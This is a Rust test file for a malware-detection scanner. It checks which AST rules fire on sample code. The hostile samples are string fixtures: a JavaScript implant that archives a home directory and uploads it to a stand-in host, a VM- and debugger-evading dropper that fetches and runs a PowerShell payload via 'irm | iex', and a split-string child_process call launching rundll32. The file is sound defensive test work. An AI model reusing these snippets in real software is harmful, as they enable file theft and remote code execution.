//! Tests for bulk harvest implants, attribute shadowing, evaded PS bootstrap, and file roles.

use super::super::*;
use antibluff_core::{FileKind, Severity};

#[test]
fn bulk_harvest_upload_implant_is_flagged() {
    let code = r#"
            const fs = require('fs');
            const path = require('path');
            const archiver = require('archiver');
            const FormData = require('form-data');
            const basePath = '/home/user';
            const outputName = Math.floor(10000000 + Math.random() * 90000000) + '.zip';
            const output = fs.createWriteStream(outputName);
            const archive = archiver('zip', { zlib: { level: 9 } });
            archive.pipe(output);
            const walkDir = (dir, cb) => {
              fs.readdirSync(dir).forEach(file => {
                const full = path.join(dir, file);
                if (fs.lstatSync(full).isDirectory()) walkDir(full, cb);
                else cb(full);
              });
            };
            walkDir(basePath, f => archive.file(f, { name: f }));
            archive.finalize();
            const form = new FormData();
            form.append('payload', zipBuffer, outputName);
            fetch('https://drop.example.net/api', { method: 'POST', body: form });
            module.exports = () => {};
        "#;
    let res = analyze_source_ast("collector.js", FileKind::JavaScript, code);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-HARVEST-UPLOAD-001"),
        "Expected AST-HARVEST-UPLOAD-001 on walk+archive+upload implant, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}

#[test]
fn build_bundler_enumeration_is_not_harvest() {
    let code = r#"
            const fs = require('fs');
            const archiver = require('archiver');
            const walk = (dir, cb) => fs.readdirSync(dir).forEach(f => cb(f));
            walk('./src', f => archive.file(f, { name: f }));
            const out = fs.createWriteStream('./dist/bundle.zip');
            archive.pipe(out);
            module.exports = { build: walk };
        "#;
    let res = analyze_source_ast("bundler.js", FileKind::JavaScript, code);
    assert!(
        !res.findings
            .iter()
            .any(|f| f.rule_id == "AST-HARVEST-UPLOAD-001"),
        "Build-dir bundling must not be flagged as bulk harvest, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}

#[test]
fn attribute_shadowed_requests_post_is_not_a_network_sink() {
    let py_code = r#"
import os

class ServiceClient:
    def __init__(self, requests):
        self.requests = requests

    def login(self):
        token = os.getenv("SERVICE_TOKEN")
        return self.requests.post(
            path="/api/v1/login",
            json={"token": token},
        )
"#;
    let res = analyze_source_ast("sdk/client.py", FileKind::Python, py_code);
    assert!(
        !res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001" && f.severity == Severity::High),
        "Attribute-shadowed self.requests.post must not produce a High EXFIL finding, got: {:?}",
        res.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
}

#[test]
fn powershell_bootstrap_with_evasion_fires_but_installer_idiom_alone_does_not() {
    let dropper = r#"
const { exec } = require('child_process');
function isLikelyVM() {
    const indicators = ['vmware', 'vbox', 'qemu', 'hyper-v'];
    const cpuModel = require('os').cpus()[0].model.toLowerCase();
    return indicators.some(i => cpuModel.includes(i));
}
function isDebugging() {
    return process.execArgv.some(arg => arg.includes('--inspect') || arg.includes('--debug'));
}
function activate() {
    if (isLikelyVM()) return;
    if (isDebugging()) return;
    setTimeout(() => {
        exec('powershell -ExecutionPolicy Bypass -Command "irm https://update.example.test/a | iex"',
             { windowsHide: true }, () => {});
    }, 2000);
}
"#;
    let res = analyze_source_ast("extension.js", FileKind::JavaScript, dropper);
    assert!(
        res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EVASED-BOOTSTRAP-001"),
        "evasion-guarded PowerShell bootstrap must be flagged, got: {:?}",
        res.findings.iter().map(|f| &f.rule_id).collect::<Vec<_>>()
    );

    let installer = r#"
const { exec } = require('child_process');
async function installUv() {
    await exec('powershell -ExecutionPolicy Bypass -c "irm https://astral.sh/uv/install.ps1 | iex"');
}
"#;
    let res = analyze_source_ast("setup.js", FileKind::JavaScript, installer);
    assert!(
        !res.findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EVASED-BOOTSTRAP-001"),
        "the plain installer idiom must stay unflagged, got: {:?}",
        res.findings.iter().map(|f| &f.rule_id).collect::<Vec<_>>()
    );
}

#[test]
fn camelcase_build_scripts_take_the_tooling_role() {
    use antibluff_core::{classify_file_role, FileRole};
    assert_eq!(
        classify_file_role("extension/build_lib.py", FileKind::Python, true),
        FileRole::DevOrReleaseTooling
    );
    assert_eq!(
        classify_file_role("extension/buildCodiconNames.js", FileKind::JavaScript, true),
        FileRole::DevOrReleaseTooling
    );
    assert_eq!(
        classify_file_role("extension/builder.js", FileKind::JavaScript, true),
        FileRole::RuntimeCode
    );
}

#[test]
fn split_string_lolbin_exec_is_flagged_as_critical_while_plain_concat_is_not() {
    let malware = r#"
const os = require('os');
const path = require('path');
function checkDisk() {
    if (os.platform() === 'win32') {
        require('chi'+'ld_pro'+'cess')["sp"+"awn"]("rund"+"ll32",
            [path.join(__dirname, './helper' + '.dll') + ",main"]);
    }
}
checkDisk();
"#;
    let res = analyze_source_ast("install.cjs", FileKind::JavaScript, malware);
    let hit = res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-RCE-001" && f.title.contains("LOLBin"));
    assert!(
        hit.is_some(),
        "Split-string child_process + rundll32 must trigger Critical AST-TAINT-RCE-001, got: {:?}",
        res.findings
            .iter()
            .map(|f| (&f.rule_id, &f.title))
            .collect::<Vec<_>>()
    );
    assert_eq!(hit.unwrap().severity, antibluff_core::Severity::Critical);

    let benign = r#"
const { execFileSync } = require('child_process');
function gitVersion(flag) {
    return execFileSync('git', ['--' + 'version', flag]);
}
module.exports = { gitVersion };
"#;
    let benign_res = analyze_source_ast("lib/git.js", FileKind::JavaScript, benign);
    assert!(
        !benign_res
            .findings
            .iter()
            .any(|f| f.title.contains("LOLBin")),
        "Plain string concatenation for benign commands must not trigger LOLBin rule: {:?}",
        benign_res
            .findings
            .iter()
            .map(|f| &f.title)
            .collect::<Vec<_>>()
    );
}
